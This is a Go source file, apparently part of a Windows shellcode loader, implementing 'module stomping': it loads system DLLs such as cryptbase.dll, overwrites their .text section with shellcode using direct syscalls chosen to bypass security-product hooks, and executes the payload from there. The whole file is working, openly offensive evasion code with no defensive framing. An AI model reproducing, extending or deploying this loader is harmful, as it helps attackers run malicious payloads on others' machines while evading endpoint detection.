//go:build windows

package runner

import (
	"fmt"
	"go-run/internal/winsys"
	"syscall"
	"unsafe"
)

// stompTargets is the ordered list of DLLs to try for module stomping.
// These are always present in any process, have large .text sections,
// and are not actively called during normal Go runtime operation.
var stompTargets = []string{
	"cryptbase.dll",  // always mapped; rarely called directly by user code
	"sspicli.dll",    // Security Support Provider; large .text, infrequently called
	"profapi.dll",    // User profile API; present in all processes
}

// runStomp overwrites the .text section of an already-loaded DLL with the
// shellcode and executes from that region.
//
// Unlike VirtualAlloc, no new memory allocation is made — the shellcode executes
// from a region that was already mapped as part of a legitimate DLL, making the
// execution appear as a jump within an existing code region. Memory is already RX;
// it is temporarily changed to RW via NtProtectVirtualMemory (direct syscall),
// shellcode is written, then protection is restored to RX.
//
// Trade-off: the stomped DLL is permanently unusable for the process lifetime.
// Only use with DLLs whose exported functions are not needed by the payload.
func runStomp(sc []byte) error {
	modKern := syscall.NewLazyDLL("kernel32.dll")
	loadLib := modKern.NewProc("LoadLibraryA")

	for _, dll := range stompTargets {
		namePtr, _ := syscall.BytePtrFromString(dll)
		base, _, _ := loadLib.Call(uintptr(unsafe.Pointer(namePtr)))
		if base == 0 {
			continue
		}

		textBase, textSize := findDotText(base)
		if textBase == 0 || textSize < uint32(len(sc)) {
			continue
		}

		// NtProtect .text to PAGE_READWRITE (direct syscall — no VirtualProtect hook)
		addr := textBase
		size := uintptr(len(sc))
		var old uint32
		st := winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
			^uintptr(0), uintptr(unsafe.Pointer(&addr)), uintptr(unsafe.Pointer(&size)),
			pageReadWrite, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
		if st != 0 {
			continue
		}

		// Write shellcode into the stolen .text region
		dst := (*[1 << 30]byte)(unsafe.Pointer(textBase))
		copy(dst[:len(sc)], sc)
		zero(sc)

		// Restore to PAGE_EXECUTE_READ
		addr, size = textBase, uintptr(len(sc)) // refresh (NtProtect may have rounded)
		winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
			^uintptr(0), uintptr(unsafe.Pointer(&addr)), uintptr(unsafe.Pointer(&size)),
			pageExecuteRead, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)

		// Execute from the now-RX .text region
		return execThread(textBase)
	}
	return fmt.Errorf("module stomp: no suitable target DLL found (try a different target process)")
}

// findDotText walks the PE header at base and returns the virtual address and
// virtual size of the .text section, or (0, 0) if not found.
func findDotText(base uintptr) (textVA uintptr, textSize uint32) {
	if len := *(*uint16)(unsafe.Pointer(base)); len != 0x5A4D { // MZ
		return
	}
	ntOff  := *(*uint32)(unsafe.Pointer(base + 0x3C))
	if *(*uint32)(unsafe.Pointer(base + uintptr(ntOff))) != 0x4550 { // PE signature
		return
	}
	numSec := *(*uint16)(unsafe.Pointer(base + uintptr(ntOff) + 0x06))
	optSz  := *(*uint16)(unsafe.Pointer(base + uintptr(ntOff) + 0x14))
	secTbl := base + uintptr(ntOff) + 0x18 + uintptr(optSz)

	for i := uint16(0); i < numSec; i++ {
		off  := secTbl + uintptr(i)*40
		name := *(*[8]byte)(unsafe.Pointer(off))
		if name[0] == '.' && name[1] == 't' && name[2] == 'e' && name[3] == 'x' && name[4] == 't' {
			vSize := *(*uint32)(unsafe.Pointer(off + 8))
			vAddr := *(*uint32)(unsafe.Pointer(off + 12))
			return base + uintptr(vAddr), vSize
		}
	}
	return
}
